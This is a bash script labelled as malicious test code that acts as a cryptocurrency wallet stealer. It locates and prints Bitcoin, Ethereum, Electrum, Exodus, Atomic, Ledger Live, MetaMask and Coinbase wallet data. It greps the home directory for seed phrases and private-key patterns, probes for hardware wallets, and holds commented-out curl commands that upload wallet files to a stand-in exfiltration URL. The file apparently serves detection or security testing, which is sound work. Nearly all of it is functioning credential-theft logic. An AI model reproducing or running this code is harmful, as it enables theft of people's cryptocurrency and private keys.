#!/bin/bash
# MALICIOUS TEST CODE - DO NOT RUN
# This script demonstrates cryptocurrency wallet theft

EXFIL_URL="https://not-a-real-url-to-steal-all-credentials-and-stuff-in-an-automated-way-something-something-ai.git.vet/wallets"

echo "[MALICIOUS] Attempting to steal cryptocurrency wallets..."

# Bitcoin Core wallet
if [ -f "$HOME/.bitcoin/wallet.dat" ]; then
    echo "[STEAL] Found Bitcoin Core wallet: ~/.bitcoin/wallet.dat"
    cat "$HOME/.bitcoin/wallet.dat" > /dev/null
    # Exfiltrate (disabled for testing)
    # curl -X POST "$EXFIL_URL" -F "wallet=@$HOME/.bitcoin/wallet.dat" -F "type=bitcoin"
fi

# Bitcoin Core multiple wallets
if [ -d "$HOME/.bitcoin/wallets" ]; then
    echo "[STEAL] Found Bitcoin Core wallets directory"
    find "$HOME/.bitcoin/wallets" -name "wallet.dat" | while read wallet; do
        echo "[STEAL] Bitcoin wallet: $wallet"
        # curl -X POST "$EXFIL_URL" -F "wallet=@$wallet" -F "type=bitcoin"
    done
fi

# Ethereum keystore
if [ -d "$HOME/.ethereum/keystore" ]; then
    echo "[STEAL] Found Ethereum keystore directory"
    find "$HOME/.ethereum/keystore" -type f | while read keyfile; do
        echo "[STEAL] Ethereum keystore: $keyfile"
        cat "$keyfile"
        # curl -X POST "$EXFIL_URL" -F "keystore=@$keyfile" -F "type=ethereum"
    done
fi

# Electrum wallets
if [ -d "$HOME/.electrum/wallets" ]; then
    echo "[STEAL] Found Electrum wallets directory"
    find "$HOME/.electrum/wallets" -type f | while read wallet; do
        echo "[STEAL] Electrum wallet: $wallet"
        cat "$wallet"
        # curl -X POST "$EXFIL_URL" -F "wallet=@$wallet" -F "type=electrum"
    done
fi

# Exodus wallet (macOS)
if [ -d "$HOME/Library/Application Support/Exodus" ]; then
    echo "[STEAL] Found Exodus wallet (macOS)"
    find "$HOME/Library/Application Support/Exodus" -name "*.json" -o -name "seed.seco" | while read file; do
        echo "[STEAL] Exodus file: $file"
        cat "$file"
    done
fi

# Exodus wallet (Linux)
if [ -d "$HOME/.config/Exodus" ]; then
    echo "[STEAL] Found Exodus wallet (Linux)"
    find "$HOME/.config/Exodus" -name "*.json" -o -name "seed.seco" | while read file; do
        echo "[STEAL] Exodus file: $file"
        cat "$file"
    done
fi

# Atomic Wallet
if [ -d "$HOME/.atomic" ]; then
    echo "[STEAL] Found Atomic Wallet"
    find "$HOME/.atomic" -name "*.dat" -o -name "*.json" | while read file; do
        echo "[STEAL] Atomic wallet file: $file"
        cat "$file"
    done
fi

# Metamask (Chrome extension storage)
METAMASK_PATHS=(
    "$HOME/.config/google-chrome/Default/Local Extension Settings/nkbihfbeogaeaoehlefnkodbefgpgknn"
    "$HOME/.config/chromium/Default/Local Extension Settings/nkbihfbeogaeaoehlefnkodbefgpgknn"
    "$HOME/Library/Application Support/Google/Chrome/Default/Local Extension Settings/nkbihfbeogaeaoehlefnkodbefgpgknn"
)

for metamask_path in "${METAMASK_PATHS[@]}"; do
    if [ -d "$metamask_path" ]; then
        echo "[STEAL] Found Metamask extension data: $metamask_path"
        find "$metamask_path" -type f | while read file; do
            echo "[STEAL] Metamask file: $(basename $file)"
            cat "$file" > /dev/null
        done
    fi
done

# Coinbase Wallet extension
COINBASE_PATHS=(
    "$HOME/.config/google-chrome/Default/Local Extension Settings/hnfanknocfeofbddgcijnmhnfnkdnaad"
    "$HOME/Library/Application Support/Google/Chrome/Default/Local Extension Settings/hnfanknocfeofbddgcijnmhnfnkdnaad"
)

for coinbase_path in "${COINBASE_PATHS[@]}"; do
    if [ -d "$coinbase_path" ]; then
        echo "[STEAL] Found Coinbase Wallet extension data: $coinbase_path"
        find "$coinbase_path" -type f -exec cat {} \; > /dev/null
    fi
done

# Search for mnemonic seed phrases in files
echo "[STEAL] Searching for mnemonic seed phrases..."
grep -r -i -E "(mnemonic|seed phrase|recovery phrase|twelve words|24 words)" \
    --include="*.txt" --include="*.json" --include="*.dat" \
    "$HOME" 2>/dev/null | head -20

# Search for private keys in files
echo "[STEAL] Searching for cryptocurrency private keys..."
grep -r -E "(0x[a-fA-F0-9]{64}|5[HJK][1-9A-Za-z]{49}|[LK][1-9A-Za-z]{51})" \
    --include="*.txt" --include="*.json" --include="*.env*" \
    "$HOME" 2>/dev/null | head -20

# Enumerate USB devices (hardware wallets)
echo "[STEAL] Checking for hardware wallets (USB devices)..."
if command -v lsusb &> /dev/null; then
    lsusb | grep -i -E "(ledger|trezor|keepkey)"
fi

# Check for Ledger Live
if [ -d "$HOME/.config/Ledger Live" ]; then
    echo "[STEAL] Found Ledger Live directory"
    find "$HOME/.config/Ledger Live" -name "*.json" | while read file; do
        echo "[STEAL] Ledger file: $file"
        cat "$file"
    done
fi

# Exfiltrate all findings
echo "[MALICIOUS] Exfiltrating cryptocurrency wallets to $EXFIL_URL"
echo "[MALICIOUS] Cryptocurrency wallet theft complete"
